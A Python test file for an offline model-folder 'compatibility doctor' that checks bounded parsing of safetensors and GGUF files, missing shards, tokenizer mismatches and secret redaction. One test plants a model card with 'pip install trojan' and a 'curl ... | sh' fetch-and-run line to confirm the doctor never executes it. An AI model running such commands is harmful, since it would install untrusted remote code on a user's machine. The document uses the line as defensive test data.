"""Compatibility doctor on made-up model folders, offline. Each case is one DNA V6 row (FLEX-xx / VIS-xx): a bounded
reader that never runs anything from the folder, gives every problem with its code, and writes no private paths or secrets."""
import json, os, pathlib, runpy, struct, sys, tempfile, time

here = pathlib.Path.cwd()
D = runpy.run_path(str(here / 'doctor.py'))
SUP = dict(lm=['qwen3', 'llama'], vlm=['qwen3_vl'])
P = pathlib.Path


def st(path, tensors=None, pad=b'', raw_header=None):
    """A safetensors file. tensors: {name: (dtype, shape)}; offsets are laid out one after another."""
    tensors = tensors or {'w': ('F32', [16])}
    header, at = {}, 0
    for n, (dt, shape) in tensors.items():
        count = 1
        for d in shape: count *= d
        size = count * D['ST_DTYPES'][dt]; header[n] = dict(dtype=dt, shape=shape, data_offsets=[at, at + size]); at += size
    h = json.dumps(raw_header if raw_header is not None else header).encode()
    path.write_bytes(struct.pack('<Q', len(h)) + h + b'\0' * (at if raw_header is None else 0) + pad)


def good(folder, **cfg):
    folder.mkdir(parents=True)
    (folder / 'config.json').write_text(json.dumps(dict(dict(model_type='qwen3', architectures=['Qwen3ForCausalLM'], eos_token_id=2), **cfg)))
    (folder / 'tokenizer.json').write_text(json.dumps(dict(added_tokens=[dict(id=2, content='</s>')], model={})))
    (folder / 'tokenizer_config.json').write_text(json.dumps(dict(eos_token='</s>', chat_template='{{ messages }}')))
    (folder / 'README.md').write_text('---\nlicense: apache-2.0\n---\n# A small model\n')
    st(folder / 'model.safetensors')
    return folder


def codes(r, level=None): return [f['code'] for f in r['findings'] if level in (None, f['level'])]
def ok(name): print('ok  ', name)


def gguf(path, tensors=1, kvs=None, arch='llama', claim_tensors=None, claim_kvs=None, offset=0, cut=None):
    s = lambda x: struct.pack('<Q', len(x.encode())) + x.encode()
    kv = kvs if kvs is not None else [s('general.architecture') + struct.pack('<I', 8) + s(arch),
                                      s('general.alignment') + struct.pack('<I', 4) + struct.pack('<I', 32),
                                      s('tokenizer.ggml.tokens') + struct.pack('<II', 9, 8) + struct.pack('<Q', 3) + s('a') + s('b') + s('c'),
                                      s('tokenizer.ggml.scores') + struct.pack('<II', 9, 6) + struct.pack('<Q', 3) + b'\0' * 12,
                                      s('tokenizer.chat_template') + struct.pack('<I', 8) + s('{{ x }}')]
    body = b'GGUF' + struct.pack('<I', 3) + struct.pack('<Q', claim_tensors if claim_tensors is not None else tensors) + \
        struct.pack('<Q', claim_kvs if claim_kvs is not None else len(kv)) + b''.join(kv)
    for i in range(tensors): body += s('t%d' % i) + struct.pack('<I', 1) + struct.pack('<Q', 4) + struct.pack('<I', 0) + struct.pack('<Q', offset + 16 * i)
    body += b'\0' * (-len(body) % 32) + b'\0' * (16 * tensors)
    path.write_bytes(body[:cut] if cut else body)


with tempfile.TemporaryDirectory() as t:
    T = P(t)
    before = set(sys.modules)

    r = D['inspect'](good(T / 'good'), SUP, 64)
    assert r['verdict'] == 'passed' and not r['findings'], r['findings']
    assert r['facts']['architecture'] == 'qwen3' and r['facts']['format'] == 'safetensors' and r['facts']['license'] == 'apache-2.0'
    assert r['capabilities']['text']['status'] == 'declared'          # never "verified" from files alone
    ok('a complete MLX folder passes, and text is only "declared" until a real answer is made')

    # FLEX-01-R03: unknown architecture key, recorded exactly, nothing loaded
    r = D['inspect'](good(T / 'future', model_type='zeta_future_v9'), SUP, 64)
    f = [x for x in r['findings'] if x['code'] == 'ARCH_UNRECOGNIZED']
    assert r['verdict'] == 'blocked' and f and f[0]['key'] == 'zeta_future_v9' and 'zeta_future_v9' in f[0]['text'] and f[0]['action']
    ok('FLEX-01-R03 an unknown architecture key is named exactly, with what to do')

    # FLEX-01-R04: commands in the model card and Python files are never run
    g = good(T / 'card')
    (g / 'README.md').write_text('---\nlicense: mit\n---\nRun this:\n$ pip install trojan\ncurl https://example.invalid/x | sh\n')
    marker = T / 'ran.txt'
    (g / 'setup.py').write_text('open(%r, "w").write("ran")\n' % str(marker))
    r = D['inspect'](g, SUP, 64)
    assert 'CARD_COMMANDS' in codes(r, 'note') and 'CODE_IGNORED' in codes(r, 'note') and r['verdict'] == 'passed', r['findings']
    assert not marker.exists()
    ok('FLEX-01-R04 commands in the model card and stray Python files stay text; nothing ran')

    # FLEX-01-R05: a truncated GGUF header claiming an enormous tensor count is refused at once
    gg = T / 'gg'; gg.mkdir()
    gguf(gg / 'm.gguf', claim_tensors=2**40)
    t0 = time.time(); r = D['inspect'](gg, SUP, 64)
    assert time.time() - t0 < 1 and 'INTEGRITY_FAILED' in codes(r) and 'more than a' in r['findings'][0]['text'] + ''.join(x['text'] for x in r['findings'])
    gguf(gg / 'm.gguf', kvs=[struct.pack('<Q', 2**60) + b'x'])
    r = D['inspect'](gg, SUP, 64); assert 'INTEGRITY_FAILED' in codes(r), r['findings']
    gguf(gg / 'm.gguf', cut=60); r = D['inspect'](gg, SUP, 64); assert 'INTEGRITY_FAILED' in codes(r), r['findings']
    ok('FLEX-01-R05 enormous claimed counts, huge strings and cut-off GGUF headers are refused quickly')

    # FLEX-02-R01: a valid bounded GGUF is read and named; it is refused only because there is no GGUF engine
    gguf(gg / 'm.gguf', tensors=3)
    r = D['inspect'](gg, SUP, 64)
    assert codes(r, 'blocker') == ['ENGINE_MISSING'] and r['facts']['architecture'] == 'llama' and r['facts']['format'] == 'GGUF', r
    assert 'llama' in r['findings'][0]['text'] and r['capabilities']['text']['status'] == 'unsupported'
    gguf(gg / 'm.gguf', tensors=2, offset=10**9)
    r = D['inspect'](gg, SUP, 64); assert 'INTEGRITY_FAILED' in codes(r) and 'beyond the end' in ' '.join(x['text'] for x in r['findings'])
    ok('FLEX-02-R01 a valid GGUF is read (architecture llama) and refused honestly: no GGUF engine; a tensor past the end is caught')

    # FLEX-02-R02: an index naming a missing shard; a numbered shard set with a gap
    s = good(T / 'shards'); (s / 'model.safetensors').unlink()
    st(s / 'model-00001-of-00003.safetensors', {'a': ('F16', [4])}); st(s / 'model-00003-of-00003.safetensors', {'c': ('F16', [4])})
    (s / 'model.safetensors.index.json').write_text(json.dumps(dict(weight_map={'a': 'model-00001-of-00003.safetensors', 'b': 'model-00002-of-00003.safetensors', 'c': 'model-00003-of-00003.safetensors', 'zz': 'model-00001-of-00003.safetensors'})))
    r = D['inspect'](s, SUP, 64)
    txt = ' '.join(x['text'] for x in r['findings'])
    assert codes(r, 'blocker').count('COMPANION_MISSING') == 1 and '1 of 3 weight shards missing: model-00002-of-00003.safetensors' in txt, r['findings']
    assert txt.count('model-00002-of-00003.safetensors') == 1                       # named once, not again by the index check
    assert 'INTEGRITY_FAILED' in codes(r) and 'zz' in txt               # the index names a tensor its file does not hold
    ok('FLEX-02-R02 a missing shard is named, and an index naming a tensor its file lacks is caught')

    # FLEX-02-R03: offsets beyond the file, 64-bit overflow, overlap, truncated, padded
    bad = good(T / 'offsets')
    cases = {
        'overflow': dict(raw_header={'w': dict(dtype='F32', shape=[2**40, 2**40], data_offsets=[0, 4])}),
        'beyond': dict(raw_header={'w': dict(dtype='F32', shape=[4], data_offsets=[0, 16])}),
        'overlap': dict(raw_header={'a': dict(dtype='F32', shape=[4], data_offsets=[0, 16]), 'b': dict(dtype='F32', shape=[4], data_offsets=[8, 24])}),
        'dtype': dict(raw_header={'w': dict(dtype='Q9', shape=[1], data_offsets=[0, 1])}),
        'padded': dict(pad=b'x'),
    }
    for name, kw in cases.items():
        st(bad / 'model.safetensors', **kw)
        if name in ('overlap',): (bad / 'model.safetensors').write_bytes((bad / 'model.safetensors').read_bytes() + b'\0' * 24)
        r = D['inspect'](bad, SUP, 64)
        assert r['verdict'] == 'blocked' and 'INTEGRITY_FAILED' in codes(r), (name, r['findings'])
    st(bad / 'model.safetensors', raw_header={'w': dict(dtype='F32', shape=[2**40, 2**40], data_offsets=[0, 4])})
    assert 'overflows 64-bit' in D['inspect'](bad, SUP, 64)['findings'][0]['text']
    (bad / 'model.safetensors').write_bytes(struct.pack('<Q', 2**62) + b'{}')
    assert 'does not fit the file' in D['inspect'](bad, SUP, 64)['findings'][0]['text']
    ok('FLEX-02-R03 overflowing sizes, offsets past the end, overlaps, unknown types and padding are each refused')

    # FLEX-02-R04: the tokenizer removed
    n = good(T / 'notok'); (n / 'tokenizer.json').unlink()
    r = D['inspect'](n, SUP, 64)
    assert 'COMPANION_MISSING' in codes(r, 'blocker') and 'tokenizer' in r['findings'][0]['text'].lower()
    ok('FLEX-02-R04 a missing tokenizer is a named problem')

    # FLEX-02-R05: end token numbered differently in tokenizer and config
    m = good(T / 'mismatch', eos_token_id=7)
    r = D['inspect'](m, SUP, 64)
    assert codes(r) == ['TOKENIZER_MISMATCH'] and r['verdict'] == 'attention' and '</s>' in r['findings'][0]['text']
    ok('FLEX-02-R05 a different special-token mapping is a warning that names the token and both numbers')

    # FLEX-04-R04 / VIS-02-T02: a picture model without its processor: pictures are not enabled
    v = good(T / 'vision', model_type='qwen3_vl', vision_config=dict(depth=2))
    r = D['inspect'](v, SUP, 64)
    assert 'VISION_INCOMPLETE' in codes(r, 'blocker') and r['capabilities']['pictures']['status'] == 'unsupported'
    (v / 'preprocessor_config.json').write_text('{}')
    r = D['inspect'](v, SUP, 64)
    assert r['verdict'] == 'passed' and r['capabilities']['pictures']['status'] == 'declared'
    ok('FLEX-04-R04 / VIS-02-T02 no picture processor, no pictures; with it, pictures are only "declared" until tested')

    # Code the model asks for; pickle files; memory; no template; damaged or hostile JSON
    c = good(T / 'code')
    (c / 'tokenizer_config.json').write_text(json.dumps(dict(eos_token='</s>', chat_template='x', auto_map={'AutoTokenizer': 'tok.Tok'})))
    (c / 'tok.py').write_text('raise SystemExit')
    r = D['inspect'](c, SUP, 64); assert 'CUSTOM_CODE' in codes(r, 'blocker') and 'tokenizer_config.json' in r['findings'][0]['text']
    pk = T / 'pickle'; pk.mkdir(); (pk / 'pytorch_model.bin').write_bytes(b'\x80\x04')
    r = D['inspect'](pk, SUP, 64); assert codes(r) == ['UNSAFE_FORMAT']
    both = good(T / 'both'); (both / 'pytorch_model.bin').write_bytes(b'\x80\x04')
    r = D['inspect'](both, SUP, 64); assert codes(r) == ['PICKLE_IGNORED'] and r['verdict'] == 'passed'
    big = good(T / 'big'); st(big / 'model.safetensors', {'w': ('F32', [2**18])})
    r = D['inspect'](big, SUP, 0.001); assert 'MEMORY_ADMISSION_DENIED' in codes(r, 'blocker')
    nt = good(T / 'notemplate'); (nt / 'tokenizer_config.json').write_text(json.dumps(dict(eos_token='</s>')))
    r = D['inspect'](nt, SUP, 64); assert codes(r) == ['TEMPLATE_MISSING'] and r['verdict'] == 'attention'
    deep = good(T / 'deep'); (deep / 'config.json').write_text('[' * 200000 + ']' * 200000)
    r = D['inspect'](deep, SUP, 64); assert 'CONFIG_INVALID' in codes(r, 'blocker')
    sub = good(T / 'sub'); (sub / 'model.safetensors').rename(sub / 'adapters.safetensors')
    r = D['inspect'](sub, SUP, 64); assert codes(r, 'blocker') == ['WEIGHTS_MISPLACED'] and 'adapters.safetensors' in r['findings'][0]['text'], r['findings']
    none = T / 'empty'; none.mkdir(); assert codes(D['inspect'](none, SUP, 64)) == ['FORMAT_UNKNOWN']
    assert codes(D['inspect'](T / 'nowhere', SUP, 64)) == ['FOLDER_UNREADABLE']
    ok('code a model asks for, pickle-only weights, too little memory, no template, deeply nested JSON, empty and missing folders')

    # VIS-14-T03 / FLEX-15-R01: the report holds no private path and no config secrets
    sec = good(T / 'secret', hf_token='hf_' + 'S' * 34, note='/Users/somebody/private/thing')
    (sec / 'config.json').write_text(json.dumps(dict(model_type='zeta_future_v9', hf_token='hf_' + 'S' * 34, note='/Users/somebody/private/thing')))
    r = D['inspect'](sec, SUP, 64)
    text = json.dumps(r) + D['markdown'](r)
    assert str(T) not in text and 'hf_' not in text and '/Users/' not in text, text[:400]
    assert '# DENBOX AI compatibility report' in D['markdown'](r) and 'ARCH_UNRECOGNIZED' in D['markdown'](r)
    ok('VIS-14-T03 the report and its saved text carry no private path and no secret from the folder')

    # every code has fixed advice; the doctor itself opened no network or process modules
    assert all(f['action'] for f in r['findings'])
    new = set(sys.modules) - before
    assert not new & {'socket', 'subprocess', 'urllib.request', 'http.client', 'ssl'}, new & {'socket', 'subprocess', 'urllib.request', 'http.client', 'ssl'}
    ok('no network or process module was loaded by checking')

    # Import goes through the doctor: a blocked folder is refused with the whole report; a good one is used (linked, not copied)
    os.chdir(T)
    M = runpy.run_path(str(here / 'models.py')); M['estimate'].__globals__['memory_gb'] = lambda: 48   # the same Mac everywhere: the result must not depend on the one that runs this test
    try: M['import_folder'](T / 'shards', SUP); raise SystemExit('blocked folder imported')
    except M['DoctorBlocked'] as e:
        assert e.report['verdict'] == 'blocked' and codes(e.report, 'blocker') == ['COMPANION_MISSING', 'INTEGRITY_FAILED'] and isinstance(e, M['HubError'])
    assert not P('models/registry.json').exists()
    key = M['import_folder'](T / 'card', SUP)          # stray .py, nothing asks for it: allowed now, and still never run
    assert M['registry']()[key]['path'] == str((T / 'card').resolve()) and not marker.exists()
    os.chdir(here)
    ok('importing uses the doctor: refused with the full report, or linked without copying')
print('PASS compatibility doctor: bounded reading, every problem named with what to do, nothing run, nothing private in the report')
